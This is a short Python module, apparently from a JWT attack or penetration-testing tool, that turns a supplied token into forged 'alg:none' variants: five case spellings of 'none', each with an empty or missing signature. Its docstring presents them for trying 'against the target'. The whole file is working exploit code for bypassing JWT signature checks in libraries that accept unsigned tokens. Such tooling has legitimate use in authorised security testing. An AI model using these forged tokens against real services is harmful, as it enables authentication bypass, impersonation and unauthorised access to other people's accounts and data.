import json
from typing import Any

from .utils import decode_token, b64url_encode

# Case variants found to bypass naive string comparison in real libraries
_ALG_NONE_VARIANTS = ['none', 'None', 'NONE', 'nOnE', 'nONE']


def generate_alg_none_tokens(token: str) -> list[dict[str, Any]]:
    """
    Generate alg:none bypass token variants.

    Some JWT libraries only check alg.lower() == 'none', others do exact match,
    and some accept tokens with 2 parts (no trailing dot). All variants are returned
    so you can try each against the target.
    """
    header, payload, _ = decode_token(token)
    payload_b64 = token.strip().split('.')[1]

    results = []
    for alg_val in _ALG_NONE_VARIANTS:
        new_header = dict(header)
        new_header['alg'] = alg_val
        header_b64 = b64url_encode(json.dumps(new_header, separators=(',', ':')).encode())

        # Variant 1: trailing dot, empty signature (most common expectation)
        results.append({
            "alg": alg_val,
            "variant": "empty_sig  (header.payload.)",
            "token": f"{header_b64}.{payload_b64}.",
        })
        # Variant 2: no signature segment at all
        results.append({
            "alg": alg_val,
            "variant": "no_sig     (header.payload)",
            "token": f"{header_b64}.{payload_b64}",
        })

    return results
